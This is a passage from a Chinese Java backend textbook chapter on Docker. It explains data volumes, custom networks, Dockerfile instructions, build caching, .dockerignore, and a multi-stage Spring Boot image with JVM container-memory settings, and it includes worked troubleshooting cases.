### 51.7.1 删除容器后，数据去哪了

容器的可写层随容器的删除而删除。如果 MySQL 把数据文件写在可写层里， `docker rm` 一下，整个数据库 就没了。数据库、消息队列、上传的文件这类**需要比容器活得更久**的数据，必须放在容器之外，这就是**数据卷** **（Volume）**。

官方的 MySQL 镜像在 Dockerfile 中声明了 `VOLUME /var/lib/mysql` ，所以即使你忘了写 `-v` ，Docker 也会 自动创建一个名字是随机长串的**匿名卷**来存放数据。这带来一个隐蔽的陷阱：

**Shell**

` docker run -d --name m1 -e MYSQL_ROOT_PASSWORD=root123 mysql:8.4    `_# 没有写_`  -v ` `docker volume ls` _# 多了一个名字是_`  64  `_位十六进制串的匿名卷_

` docker rm -f m1                         `_# 删除容器，匿名卷还在，但已经没有人引用它_ ` docker run -d --name m1 -e MYSQL_ROOT_PASSWORD=root123 mysql:8.4    `_# 新容器拿到的是新的匿名卷_

第二个容器里看不到之前的数据——数据并没有被删除，而是留在一个“没人认领”的匿名卷里，只是你很 难再把它找回来。执行 `docker volume prune` 清理无人使用的匿名卷时，这些数据就真的没了。所以规则很 简单：**有状态的服务，一律显式挂载命名卷**。

### 51.7.2 命名卷与绑定挂载

| **对比项** | **命名卷（Named Volume）** | **绑定挂载（Bind Mount）** |
| --- | --- | --- |
| 写法 | `-v minimall-mysql-data:/var/lib/mysql` | `-v ./docker/mysql/init:/docker-entrypoint-initdb.d:ro` |
| 数据在哪里 | 由 Docker 管理，Linux 上位于`/var/lib/docker/volumes/` 下 | 宿主机上你指定的目录或文件 |
| 典型用途 | 数据库、Redis、RabbitMQ 的数据目录 | 配置文件、初始化脚本、开发时挂载的源码 |
| 权限 | Docker 负责；空卷首次挂载时会复制镜像里该目录原有的内容 | 宿主机文件的属主和权限原样生效，常出现权限问题 |
| 跨平台 | 各平台行为一致 | Windows、macOS 上路径写法和读写性能都有差异 |

冒号左边**以 /** **、** `./` **或 ~ 开头**（或是 Windows 盘符路径）时是绑定挂载，否则被当作命名卷的名字；名字 对应的卷不存在时 Docker 会自动创建。末尾的 `:ro` 表示只读挂载，容器里的进程无法修改这些文件，初始 化脚本、配置文件都应该这样挂。也可以用更明确的 `--mount` 写法： `--mount`

`type=volume,source=minimall-mysql-data,target=/var/lib/mysql` 。 管理数据卷的命令：

| Java 后端开发完整自学教材 · 第四卷 |  |  | 第 51 章 Docker 与 Docker Compose |
| --- | --- | --- | --- |
|  |  |  | **Shell** |
| docker volume ls | _#_  | _列出所有卷_ |  |

docker volume inspect minimall-mysql-data _# 查看卷的详细信息_ docker volume rm minimall-mysql-data _# 删除卷（数据随之删除，没有回收站）_

### docker volume inspect 的示例输出：

**JSON**

\[ {

 "CreatedAt": "2026-03-15T02:00:00Z", "Driver": "local",

 "Labels": null, "Mountpoint": "/var/lib/docker/volumes/minimall-mysql-data/\_data",

 "Name": "minimall-mysql-data", "Options": null,

 "Scope": "local" }

\]

### Mountpoint 是卷在 Docker 主机上的真实路径。注意在 Docker Desktop 中，这个路径位于 WSL 2 的

### Linux 虚拟机里，不在 Windows 的 C 盘上，所以在资源管理器里找不到它，这是正常的。

### 警告 docker volume rm 与 down -v 会永久删除数据

删除数据卷没有任何确认提示，也没有回收站。本地学习环境删就删了，但千万不要在保存真实数据的 机器上随手执行 docker volume rm 、 docker volume prune 或 51.12 节的 docker compose down -v 。 生产环境的数据还应该定期用 mysqldump 等工具备份到容器和数据卷之外（第 52 章），数据卷不是备 份。

## 51.7.3 实验：MySQL 数据持久化

### 下面用 51.5.1 节那个挂载了命名卷 minimall-mysql-data 的容器做一次“删除重建”实验：

**Shell**

docker exec -it minimall-mysql mysql -uminimall -pminimall123 minimall \\ -e "CREATE TABLE ping (id INT PRIMARY KEY); INSERT INTO ping VALUES (1);"

docker rm -f minimall-mysql _# 彻底删除容器_ docker run -d --name minimall-mysql -p 127.0.0.1:3306:3306 \\

 -e MYSQL\_ROOT\_PASSWORD=root123 \\ -v minimall-mysql-data:/var/lib/mysql mysql:8.4 _# 用同一个卷重建_

docker exec -it minimall-mysql mysql -uminimall -pminimall123 minimall \\ -e "SELECT \* FROM ping;" _# 等 MySQL 启动完成后再执行_

最后一条命令仍能查出 id = 1 的那一行。注意重建时只写了 MYSQL\_ROOT\_PASSWORD ，没有再写 MYSQL\_DATABASE 和 MYSQL\_USER ， minimall 库和用户却都在——因为它们本来就保存在数据卷里。MySQL 镜像的入口脚本在启动时检查数据目录：**已经初始化过，就跳过全部初始化步骤**（包括创建用户和执行初始化 SQL）。这个行为在 51.13 节非常重要。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**调试训练** **绑定挂载的日志目录 Permission denied** **现象（Symptom）**：在 Linux 服务器上运行 MiniMall 镜像，希望把日志文件写到宿主机目录 `/data/minimall/logs` ，于是加了 `-v /data/minimall/logs:/app/logs` ，并在配置中设置 `logging.file.name=/app/logs/minimall.log` 。应用能启动，但日志文件始终没有生成。 **错误信息（Error Message）**： `docker logs` 的最前面有一段 Logback 自己的报错，后面跟着一长串 堆栈，然后应用照常启动（长行按页面宽度折行）：

```
02:00:05,861 |-ERROR in ch.qos.logback.core.rolling.RollingFileAppender[FILE] - openFile(/app/logs/minimall.log,true) call failed. java.io.FileNotFoundException: /app/logs/minimall.log
(Permission denied)
```

| 笔者在本机用一个去掉了写权限的目录复现过：Spring Boot 3.5 打印这段报错后仍然输出了  |  |  | `Started` |
| --- | --- | --- | --- |
| `MiniMallApplication` ，只是日志文件一直没有出现（Windows 上括号里是  | `Access is denied` |  | ，Linux |
| 容器中是 `Permission denied` ）。 |  |  |  |

**可能原因（Possible Causes）**：1. 容器内的进程用户对挂载目录没有写权限；2. 启用了 SELinux 的系 统（如 RHEL、Rocky Linux）拒绝容器访问未授权的目录；3. 目录路径写错，Docker 自动创建了一个 属于 root 的空目录。

**排查过程（Investigation）**：1. 看容器里的进程是谁： `docker exec minimall-app id` ，显示 `minimall` 用户（51.10 节镜像中创建的非 root 系统用户）。2. 看目录权限： `docker exec minimall-` `app ls -ld /app/logs` ，属主是 `root` ，权限 `drwxr-xr-x` 。3. 宿主机上 `ls -ld /data/minimall/logs` 结果相同——绑定挂载会把宿主机目录的属主和权限原样带进容器。

**根本原因（Root Cause）**：宿主机目录由 root 创建，只有 root 能写；而容器里的应用以非 root 用户 运行（这是正确的安全做法），对这个目录没有写权限。Linux 只认数字 UID/GID，不认用户名（第 50 章的权限模型）。

**修复（Fix）**：首选方案是**不往容器里的文件写日志**，直接输出到标准输出，由 Docker 收集（51.15 节），删掉 `logging.file.name` 即可。确实需要文件时，把宿主机目录的属主改成容器用户的 UID：

**Shell**

` docker exec minimall-app id -u                  `_# 查出容器用户的_`  UID `_，例如_`  999 ` `sudo` ` chown -R 999:999 /data/minimall/logs       `_# 宿主机上按数字_`  UID  `_授权_

SELinux 系统上还要在挂载参数末尾加 `:z` ，让 Docker 为目录打上允许容器访问的标签。 **预防（Prevention）**：容器中的应用默认只输出到 stdout；需要挂载可写目录时，优先用命名卷 （Docker 会处理初始权限），用绑定挂载就提前规划好 UID。

| **51.8 网络 Network**  |  | **MUST KNOW** |
| --- | --- | --- |
| **51.8.1 默认 bridge 网络** | **51.8.1 默认 bridge 网络** | **51.8.1 默认 bridge 网络** |
| Docker 安装后自带几个网络， |  | `docker network ls` 的示例输出： |

```
NETWORK ID     NAME      DRIVER    SCOPE
```

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose `7b9d1f3a5c7e   host      host      local`

```
9e2a4c6e8b0d   none      null      local
```

不指定 `--network` 时，容器加入名为 `bridge` 的**默认桥接网络**，各自获得一个 `172.17.0.x` 这样的内部 IP。 同一网络中的容器可以用 IP 互相访问，但在默认 bridge 网络上**不能用容器名互相访问**。容器的 IP 每次重建 都可能变化，把 IP 写进配置文件显然不可行。 `host` 驱动让容器直接使用宿主机的网络栈（Linux 上直接可 用；Docker Desktop 从 4.34 起要在设置中手动开启，并且有限制；隔离性也随之消失）， `none` 则是完全 没有网络。

### 51.8.2 自定义网络与内置 DNS

解决办法是创建**自定义桥接网络（User-defined Bridge Network）**。在自定义网络中，Docker 内置的 DNS 服务（容器内的地址是 `127.0.0.11` ）会把**容器名解析成容器当前的 IP**，所以容器名就是主机名：

**Shell**

` docker rm -f minimall-mysql       `_# 先删掉前面的容器：两个_`  MySQL  `_不能同时使用同一个数据卷_ `docker network create minimall-net`

```
docker run -d --name mysql --network minimall-net \
  -e MYSQL_ROOT_PASSWORD=root123 -e MYSQL_DATABASE=minimall \
  -e MYSQL_USER=minimall -e MYSQL_PASSWORD=minimall123 \  -v minimall-mysql-data:/var/lib/mysql mysql:8.4
docker run --rm --network minimall-net eclipse-temurin:21-jre getent hosts mysql
```

最后一条命令在同一网络里启动一个临时容器，用 `getent` 查询主机名 `mysql` ，示例输出：

```
172.18.0.2      mysql
```

`172.18.0.x` 是自定义网络的网段。 `docker network inspect minimall-net` 可以看到这个网络里有哪些容 器、各自的 IP。一个容器可以同时加入多个网络（ `docker network connect` ），这常用来做隔离：例如数据 库只加入后端网络，Nginx 只加入前端网络，应用两个网络都加入。

### 51.8.3 让应用容器连接 MySQL 容器

有了自定义网络，应用容器连接数据库时，JDBC URL 的主机名写成 MySQL 的**容器名**，不需要映射 MySQL 的端口：

**Shell**

```
docker run -d --name minimall-app --network minimall-net -p 8080:8080 \
  -e DB_URL="jdbc:mysql://mysql:3306/minimall?serverTimezone=UTC&characterEncoding=utf8" \  -e DB_USERNAME=minimall -e DB_PASSWORD=minimall123 \
  minimall:1.0.0
```

`DB_URL` 等变量会覆盖 `application.yml` 中的占位符（51.13 节）。这里只演示了 MySQL；MiniMall 还需 要 Redis 和 RabbitMQ，用 `docker run` 要再写两段同样长的命令，还要自己保证启动顺序——这正是下一 部分 Docker Compose 要解决的问题。而且 Compose 会自动为每个项目创建自定义网络，**服务名**直接就是 主机名。

**开发者思维** **为什么用名字而不是 IP** 服务之间用名字通信，是分布式系统的通用原则：IP 是“现在在哪里”，名字是“它是谁”。容器重 建、扩容、迁移到另一台机器时 IP 都会变，名字不变。你在第 58 章的服务注册与发现、第 51.16 节

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### Kubernetes 的 Service 中会再次看到同一个思想：调用方只认一个稳定的名字，名字背后的实例可以随 时替换。

### 51.9 Dockerfile 基础 MUST KNOW

### 51.9.1 常用指令

### 到目前为止用的都是别人做好的镜像。要把 MiniMall 做成镜像，需要写一份 Dockerfile：一个纯文本文

### 件，每行一条指令（Instruction），告诉 Docker 从哪个基础镜像开始、复制哪些文件、执行哪些命令、容 器启动时运行什么。先看一个最简单的版本，它要求你已经在本机用 `mvn package` 打好了 jar：

`Dockerfile`**（单阶段写法，仅用于理解指令）** **Dockerfile**

```
FROM eclipse-temurin:21-jreWORKDIR /app
COPY target/minimall.jar app.jarEXPOSE 8080
ENTRYPOINT ["java", "-jar", "app.jar"]
```

### 五行分别是：以 Temurin 21 的 JRE 镜像为基础；把工作目录设为 `/app` ；把构建上下文中的 jar 复制成

### `/app/app.jar` ；声明应用监听 8080；容器启动时执行 `java -jar app.jar` 。常用指令汇总如下：

| **指令** | **作用** | **要点** |
| --- | --- | --- |
| `FROM` | 指定基础镜像 | 多阶段构建中每个 `FROM` 开始一个新阶段，可用 ` AS  `名字命名 |
| `WORKDIR` | 设置后续指令的工作目录 | 目录不存在时自动创建；不要用 `RUN cd` 代替 |
| `COPY` | 从构建上下文或其他阶段复制文件 | `--from=`阶段名 从前面的阶段复制； `--chown` 设置属主 |
| `ADD` | 类似 `COPY` ，还能自动解压本地 tar 包、下载URL | 行为隐式，一般优先用 `COPY` |
| `RUN` | 构建时执行命令，结果保存为新的一层 | 多条相关命令用 `&&` 连成一条，减少层数 |
| `ENV` | 设置环境变量 | 构建时与容器运行时都有效，会写进镜像 |
| `ARG` | 构建参数， `docker build --build-arg` 传入 | 只在构建时有效，不会出现在运行的容器里 |
| `EXPOSE` | 声明容器打算监听的端口 | 只是文档作用，发布端口靠 `-p` （51.6 节） |
| `USER` | 之后的 `RUN` 和容器主进程使用的用户 | 运行应用前切换到非 root 用户 |
| `ENTRYPOINT` | 容器的主程序 | 推荐 exec 形式（JSON 数组） |
| `CMD` | 默认命令或默认参数 | 会被 ` docker run  `镜像 参数 整体替换 |
| `HEALTHCHECK` | 镜像自带的健康检查 | 本章把健康检查写在 `compose.yaml` 里（51.12 节） |

### 警告 不要用 ARG 或 ENV 传递密码

### `ENV DB_PASSWORD=xxx` 会原样写进镜像的配置，任何拿到镜像的人用 `docker inspect` 就能看到； `ARG` 虽然不进入运行的容器，但会留在 `docker image history` 和构建记录中。Docker 官方文档明确不建议 用构建参数传递密钥。密码一律在运行时通过环境变量、挂载的文件或编排平台的 Secret 注入（51.13

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

节、51.16 节）；构建过程中确实需要密钥（例如访问私有 Maven 仓库）时，使用 `RUN --` `mount=type=secret` 。

### 51.9.2 ENTRYPOINT 与 CMD

两条指令都和“容器启动时执行什么”有关，各有两种写法：**exec 形式**（JSON 数组，如 `["java", "-jar",` `"app.jar"]` ）直接执行程序；**shell 形式**（ `java -jar app.jar` ）实际执行的是 `/bin/sh -c "java -jar` `app.jar"` 。它们的组合规则如下（镜像名用 `minimall` 代替）：

| **Dockerfile 中的写法** | `docker run minimall` **执行** | `docker run minimall --``server.port=9090` **执行** |
| --- | --- | --- |
| `ENTRYPOINT ["java","-jar","app.jar"]` | `java -jar app.jar` | `java -jar app.jar --server.port=9090` |
| `CMD ["java","-jar","app.jar"]` | `java -jar app.jar` | 把 `--server.port=9090` 当命令执行，找不到程序，退出码 127 |
| 上面的 ENTRYPOINT 加 `CMD ["--spring.profiles.active=prod"]` | `java -jar app.jar --spring.profiles.active=prod` | `java -jar app.jar --server.port=9090` （CMD 被整体替换） |
| `ENTRYPOINT java -jar app.jar` （shell 形式） | `/bin/sh -c "java -jarapp.jar"` | 追加的参数被忽略 |

（表中假设基础镜像没有自己的 ENTRYPOINT。 `eclipse-temurin` 镜像自带一个处理 CA 证书的入口脚本， 只写 CMD 时会先运行这个脚本，再由它 exec 你的命令，结果相同；自己写了 ENTRYPOINT 就会覆盖 它。）规律是：**ENTRYPOINT 决定“运行哪个程序”，CMD 提供“默认参数”**， `docker run` 镜像名后面 的内容替换 CMD、追加到 ENTRYPOINT 之后。确实需要换掉主程序时，用 `docker run --entrypoint` 。所 以 Spring Boot 镜像的惯用写法是 exec 形式的 ENTRYPOINT，运行时想加参数直接写在镜像名后面。

**常见错误** **shell 形式的 ENTRYPOINT 导致无法优雅停机** **错误写法**：

**Dockerfile** `ENTRYPOINT java -jar /app/app.jar`

**后果**：按 Docker 官方文档的说明，shell 形式会让程序作为 `/bin/sh -c` 的子进程启动，1 号进程是 `sh` ，而 `sh` 不会把信号转发给子进程。 `docker stop` 发出的 SIGTERM 到不了 Java，Spring Boot 的 优雅停机（第 30 章）不会执行；10 秒后 Docker 发 SIGKILL 强行杀掉，退出码 137，正在处理的请求 直接中断。（有些 shell 会把最后一条命令直接 exec，表现因基础镜像而异，不要依赖这种行为。） **正确写法**：使用 exec 形式 `ENTRYPOINT ["java", "-jar", "/app/app.jar"]` ，让 `java` 自己成为 1 号进 程。如果确实需要先用脚本做些准备工作，脚本的最后一行写 `exec java -jar /app/app.jar` ，用 `exec` 让 Java 进程**替换**掉 shell 进程。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 51.9.3 构建缓存与指令顺序

`docker build` 执行每条指令前，先检查有没有可以复用的**构建缓存（Build Cache）**：基于同一个父层、执 行同一条指令，就直接复用上次的结果； `COPY` 和 `ADD` 还会比较被复制文件的内容。核心规则只有一条：**某** **一步的缓存一旦失效，它后面的所有步骤都要重新执行**。看一个反例：

**Dockerfile**

```
FROM maven:3.9-eclipse-temurin-21 AS buildWORKDIR /workspace
COPY . .
RUN mvn -B package -DskipTests
```

`COPY . .` 复制了整个项目，任何一个 Java 文件的改动都会让它的缓存失效，于是下一步的 `mvn package` 每 次都从零开始下载上百 MB 的依赖。正确的顺序是**把变化少的放前面，变化多的放后面**：先单独复制 `pom.xml` 下载依赖，再复制源码打包（51.10 节）。两种写法在不同修改下的表现：

| **修改内容** | **反例中重新执行的步骤** | **正确顺序中重新执行的步骤** |
| --- | --- | --- |
| 只改了 Java 代码 | 复制全部文件、下载全部依赖、编译打包 | 只有复制源码、编译打包；依赖层命中缓存 |
| 改了 `pom.xml` | 复制全部文件、下载全部依赖、编译打包 | 下载依赖、复制源码、编译打包 |
| 什么都没改 | 全部命中缓存 | 全部命中缓存 |

日常开发中最频繁的是第一种修改，节省的就是每次几十秒到几分钟的依赖下载。同样的道理， `RUN apt-get` `update` 不要和 `apt-get install` 拆成两条： `RUN` 的缓存只看命令文本是否变化，单独的 `update` 层会被永久 缓存，之后新增软件包时用的仍是很久以前的软件包索引。

### 51.9.4 构建上下文与 .dockerignore

`docker build -t minimall:1.0.0 .` 最后的那个 . 是**构建上下文（Build Context）**：客户端把这个目录下 的文件打包发送给构建器， `COPY` 只能访问上下文里的文件，写 `COPY ../xxx` 是无效的。上下文根目录下的 `.dockerignore` 文件列出不需要发送的文件，语法类似 `.gitignore` ：每行一个模式，支持 \* 、 ? 和匹配任 意层目录的 `**` ， # 开头是注释， ! 开头表示例外（重新包含），多条规则匹配同一个文件时**最后一条生** **效**。本章工程的 `.dockerignore` ：

`ch51-docker/.dockerignore` # 构建只需要`  pom.xml  `和`  src/ `。其余文件不发送给`  Docker `：

\# 构建上下文更小、更快，也避免把本机的密钥和构建产物带进镜像。 `target/`

```
.git/
.gitignore
.idea/
.vscode/
*.iml*.log
```

\# 环境变量文件里有密码，绝不能进入镜像 `.env`

```
.env.*
```

\# 运行时才需要的文件（` compose  `配置、` MySQL  `初始化脚本、文档） `compose.yaml`

```
docker/
```

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose `*.md`

` # Dockerfile  `与`  .dockerignore  `本身仍会交给构建器使用，但不能再被`  COPY  `进镜像 `Dockerfile*`

```
.dockerignore
```

它带来两个好处。一是**快**：笔者统计，这个工程剩下的 `pom.xml` 和 `src/` 一共只有 14,849 字节；不忽略的 话，仅 `target/` 中的 fat jar 就有 42,588,020 字节，真实项目再加上 `.git` 目录，上下文动辄几百 MB。二 是**安全**： `.env` 和 IDE 的配置文件不会因为一句 `COPY . .` 被悄悄打进镜像。

**调试训练** **COPY 失败，提示文件 not found** **现象（Symptom）**：同事把 51.9.1 节的单阶段 Dockerfile 放进了本章工程，先执行 `mvn package` 确 认 `target/minimall.jar` 存在，再执行 `docker build -t minimall:0.1 .` ，构建在 COPY 这一步失 败。

**错误信息（Error Message）**（BuildKit 的示例输出，中间的引用 ID 已省略）：

```
ERROR: failed to build: failed to solve: failed to compute cache key: failed to calculate checksumof ref ...: "/target/minimall.jar": not found
```

**可能原因（Possible Causes）**：1. jar 的文件名或路径与 Dockerfile 中写的不一致；2. 构建上下文不 是项目根目录（例如在上一级目录执行了 `docker build` ）；3. 文件存在，但被 `.dockerignore` 排除 了。

**排查过程（Investigation）**：1. `ls target/` 确认文件名就是 `minimall.jar` （ `pom.xml` 中用 `finalName` 固定了它）。2. 确认命令是在工程根目录执行的，最后的上下文参数是 . 。3. 打开 `.dockerignore` ，第一行就是 `target/` 。

**根本原因（Root Cause）**：错误信息中的 `not found` 指的是“**构建上下文里**找不到”，而不是“磁盘 上找不到”。 `target/` 被 `.dockerignore` 排除，根本没有发送给构建器， `COPY` 自然找不到它。 **修复（Fix）**：二选一。保留单阶段写法，就把 `.dockerignore` 第一行的 `target/` 换成下面两行，重新 包含这个 jar（例外规则要写在排除规则之后）：

```
target/*
!target/minimall.jar
```

更推荐的做法是改用 51.10 节的多阶段构建，在镜像里完成编译，本机的 `target/` 永远不需要进入上下 文。

**预防（Prevention）**：修改 `.dockerignore` 后想一想 Dockerfile 里每一条 `COPY` 需要哪些文件；构建 失败时先确认“文件是否在上下文里”，再确认路径。

### 51.10 Spring Boot Dockerfile 逐行解释 MUST KNOW

### 51.10.1 完整的多阶段 Dockerfile

单阶段写法有个根本问题：镜像的内容取决于**构建它的那台电脑**上的 JDK、Maven 和本地仓库，又回到了 “在我电脑上能跑”。**多阶段构建（Multi-stage Build）**在一个 Dockerfile 里写多个 `FROM` ：前一个阶段带

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 着 JDK 和 Maven 负责编译打包，最后一个阶段只从前面的阶段复制出 jar，其余东西全部丢弃。这是本章工 程最终使用的 Dockerfile：

**ch51-docker/Dockerfile** **Dockerfile**

_# syntax=docker/dockerfile:1_ _# MiniMall 应用镜像：多阶段构建（第 51.10 节逐行讲解）_

_# 构建：docker build -t minimall:1.0.0 ._ _# 完整环境（应用 + MySQL + Redis + RabbitMQ）：docker compose up -d --build_

_# ---------- 第一阶段：构建（带 JDK 和 Maven，只用来编译打包） ----------_ FROM maven:3.9-eclipse-temurin-21 AS build

WORKDIR /workspace

_# 先只复制 pom.xml 并下载依赖和插件：只要 pom.xml 不变，这一层就直接命中缓存_ COPY pom.xml .

RUN mvn -B -q dependency:resolve dependency:resolve-plugins

_# 再复制源码并打包；测试在 CI 中单独执行（第 53 章），构建镜像时跳过_ COPY src ./src

RUN mvn -B -q package -DskipTests

_# ---------- 第二阶段：运行（只有 JRE 和 jar，不带 JDK、Maven 和源码） ----------_ FROM eclipse-temurin:21-jre

WORKDIR /app

_# 创建系统用户 minimall：即使应用被攻破，攻击者也拿不到容器里的 root 权限_ RUN groupadd --system minimall && useradd --system --gid minimall --no-create-home minimall

COPY --from=build /workspace/target/minimall.jar app.jar

USER minimall EXPOSE 8080

_# MaxRAMPercentage=75.0：最大堆 = 容器内存限制的 75%，其余留给元空间、线程栈等_ _# ExitOnOutOfMemoryError：堆溢出时立即退出，交给重启策略拉起新进程，而不是带病运行_ _# TZ 与 user.timezone：操作系统和 JVM 的时区都固定为 UTC（第 13 章的约定）_ ENV TZ=UTC \\

 JAVA\_TOOL\_OPTIONS="-XX:MaxRAMPercentage=75.0 -XX:+ExitOnOutOfMemoryError -Duser.timezone=UTC"

_# exec 形式（JSON 数组）：java 就是 1 号进程，能直接收到 docker stop 发出的 SIGTERM_ ENTRYPOINT \["java", "-jar", "/app/app.jar"\]

### 两个阶段的分工：

### build 阶段：maven:3.9-eclipse-temurin-21

JDK 21 + Maven 3.9，下载依赖、编译、打包

COPY --from=build 只复制 target/minimall.jar

### 运行阶段：eclipse-temurin:21-jre

只有 JRE、一个非 root 用户和 app.jar

docker build -t minimall:1.0.0 .

### 最终镜像 minimall:1.0.0

不含源码、Maven、本地仓库和 JDK 编译工具

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 51.10.2 第一阶段：构建

- `# syntax=docker/dockerfile:1` ：**解析器指令**，必须是文件第一行。它让 BuildKit 在构建前取用 Dockerfile 语法 1.x 的最新稳定版，这样即使本机的 Docker 版本较旧，也能使用 `RUN --mount` 等较新的 语法。
- `FROM maven:3.9-eclipse-temurin-21 AS build` ：官方 Maven 镜像，内含 Maven 3.9 和 Temurin JDK 21，与本书的版本基线一致。 `AS build` 给这个阶段命名，后面用 `--from=build` 引用。
- `WORKDIR /workspace` ：后续指令都在 `/workspace` 下执行。
- `COPY pom.xml .` 和 `RUN mvn ... dependency:resolve dependency:resolve-plugins` ：**先复制 pom、单** **独下载依赖**，这是 51.9.3 节缓存规则的直接应用。 `dependency:resolve` 下载项目的全部依赖， `dependency:resolve-plugins` 下载构建要用的插件。 `-B` 是批处理模式（不输出交互式的下载进度条，日 志更干净）， `-q` 只输出错误。
- `COPY src ./src` 和 `RUN mvn -B -q package -DskipTests` ：复制源码并打包。 `pom.xml` 中的 `<finalName>minimall</finalName>` 把产物固定为 `target/minimall.jar` ，Dockerfile 不必随版本号修 改。 `-DskipTests` 跳过测试，因为测试应该在 CI 中作为独立的一步执行（第 53 章）：镜像构建环境里通 常没有测试需要的数据库，而且测试失败时你希望看到的是测试报告，而不是一次失败的镜像构建。

**深入原理** **笔者实测：dependency:go-offline 并不总能下载全部依赖** 很多教程（以及 Maven 官方镜像的说明）在这一步使用 `mvn dependency:go-offline` 。笔者为了验证这 一步，在本机用一个**全新的空本地仓库**模拟镜像构建（ `-Dmaven.repo.local` 指向新目录，相当于容器里 空的 `/root/.m2` ），结果如下：

| **依赖层使用的命令** | **耗时** | **仓库大小** | **之后离线打包（** `mvn -o package -``DskipTests` **）** |
| --- | --- | --- | --- |
| `dependency:go-offline` | 2 分 9秒 | 143 MB，360个 jar | 失败：找不到 8 个依赖；在线打包时又补下了 14 个 jar |
| `dependency:resolvedependency:resolve-plugins` | 1 分 59秒 | 126 MB | 成功 |

go-offline 漏掉的正是**被 Spring Boot 的依赖管理改过版本**的传递依赖：它按照 MyBatis、Lettuce 等 库自己的 pom 下载了 `reactor-core` 3.6.6、 `spring-boot-starter-jdbc` 3.5.0，而项目实际使用的是 Spring Boot 3.5.16 管理的 3.7.19 和 3.5.16。于是下一步 `package` 还得在线补下 14 个 jar，依赖层的 缓存效果打了折扣，还白白多下了一堆用不上的旧版本。

所以本书改用 `dependency:resolve dependency:resolve-plugins` 。第二个 `RUN` 仍然**不加** `-o` ：万一某 个插件在运行时还要下载别的东西，只是多下载一点，而不是整个构建失败。更进一步的优化是 BuildKit 的缓存挂载 `RUN --mount=type=cache,target=/root/.m2 mvn ...` ：本地仓库保存在构建器的缓 存里，即使 `pom.xml` 变了也只需要下载新增的依赖。不过它要求构建器一直保留这份缓存：GitHub Actions 的 `type=gha` 缓存只保存镜像层，不保存缓存挂载的内容（第 53 章），所以第 53 章和第 65 章 LearnHub 的 Dockerfile 都采用上面的分层写法。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 51.10.3 第二阶段：运行

- `FROM eclipse-temurin:21-jre` ：第二个 `FROM` 开始一个全新的阶段，前一阶段的 JDK、Maven、源码和 本地仓库都不会进入最终镜像。运行 Spring Boot 只需要 JRE。笔者查询 Docker Hub 时， `maven:3.9-` `eclipse-temurin-21` 的 amd64 版本压缩后约 245 MB， `eclipse-temurin:21-jre` 约 115 MB；如果只 用一个阶段、在 Maven 镜像里编译后直接运行（练习 51-17），还要再加上一百多 MB 的本地仓库（笔 者实测约 126 MB）、源码和编译产物，镜像会大出好几倍。不要使用已经废弃的 `openjdk` 官方镜像。
- `RUN groupadd --system minimall && useradd --system --gid minimall --no-create-home minimall` ： 创建一个系统组和系统用户，不创建家目录。基础镜像没有 `USER` 指令，默认以 root 运行。
- `COPY --from=build /workspace/target/minimall.jar app.jar` ：从 build 阶段复制 jar，得到 `/app/app.jar` 。文件属主是 root、权限 644， `minimall` 用户可以读、不能改，这正是我们想要的。
- `USER minimall` ：之后的指令以及容器的主进程都以 `minimall` 运行。为什么不用 root，第 50 章已经讲 过“不要用 root 运行应用”；在容器里同样如此，万一应用有远程代码执行漏洞，攻击者拿到的只是一 个普通用户，权限受限。
- `EXPOSE 8080` ：说明应用监听 8080。
- `ENV TZ=UTC JAVA_TOOL_OPTIONS=...` ：时区与 JVM 参数，下一节详解。
- `ENTRYPOINT ["java", "-jar", "/app/app.jar"]` ：exec 形式， `java` 是 1 号进程（51.9.2 节）。

**最佳实践** **运行镜像只放运行需要的东西** 最终镜像越小，拉取越快、启动越快，**攻击面**也越小——里面没有编译器、没有 Maven、没有源码，攻 击者能利用的工具就越少。检查标准：最终阶段的 `FROM` 是 JRE 而不是 JDK；只 `COPY --from` 需要的产 物；不在运行镜像里 `apt-get install` 调试工具（需要时用 `docker exec` 临时排查，或者用调试专用 的镜像）；以非 root 用户运行。

### 51.10.4 JVM 参数、时区与编码

`-XX:MaxRAMPercentage=75.0` 。第 15 章讲过：不指定 `-Xmx` 时，JVM 默认把最大堆设为“可用内存”的 25%；从 JDK 10 起 JVM 能识别容器的 cgroup 内存限制，“可用内存”就是容器的内存上限。1 GB 的容 器只给堆 256 MB 太浪费，用百分比参数就能让同一个镜像自动适配不同规格的容器。笔者在本机用 - `XX:MaxRAM` 模拟容器的内存上限，真实输出的最大堆如下：

| **命令** | `Max. Heap Size (Estimated)` |
| --- | --- |
| `java -XshowSettings:vm -version` （物理内存约 15 GB） | 3.80G |
| `java -XX:MaxRAMPercentage=75.0 -XshowSettings:vm -version` | 11.41G |
| 再加 `-XX:MaxRAM=1g` （相当于 1 GB 的容器） | 768.00M |
| 再加 `-XX:MaxRAM=512m` （相当于 512 MB 的容器） | 384.00M |

为什么不是 100%？堆之外还有元空间、线程栈、代码缓存、直接内存，它们都算在容器的内存配额里（第 15 章）。堆把配额占满，进程总内存必然超限，被内核直接杀掉（51.14 节的 137）。一般从 60%–75% 起 步，再根据监控到的非堆内存调整。

`-XX:+ExitOnOutOfMemoryError` 。堆内存溢出时立即退出（第 15 章实测的退出码是 3），交给重启策略拉起 一个干净的新进程，而不是让一个已经“内存坏了”的进程继续响应请求。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**JAVA\_TOOL\_OPTIONS** 。把 JVM 参数放在这个环境变量里，JVM 启动时会自动读取，并在标准错误中打印一行 提示，所以 docker logs 的第一行就是它。好处是不改镜像就能调整参数： docker run -e JAVA\_TOOL\_OPTIONS="-XX:MaxRAMPercentage=60.0 ..." minimall:1.0.0 会**整体替换**镜像中的默认值，记得把 其他参数一起写上。

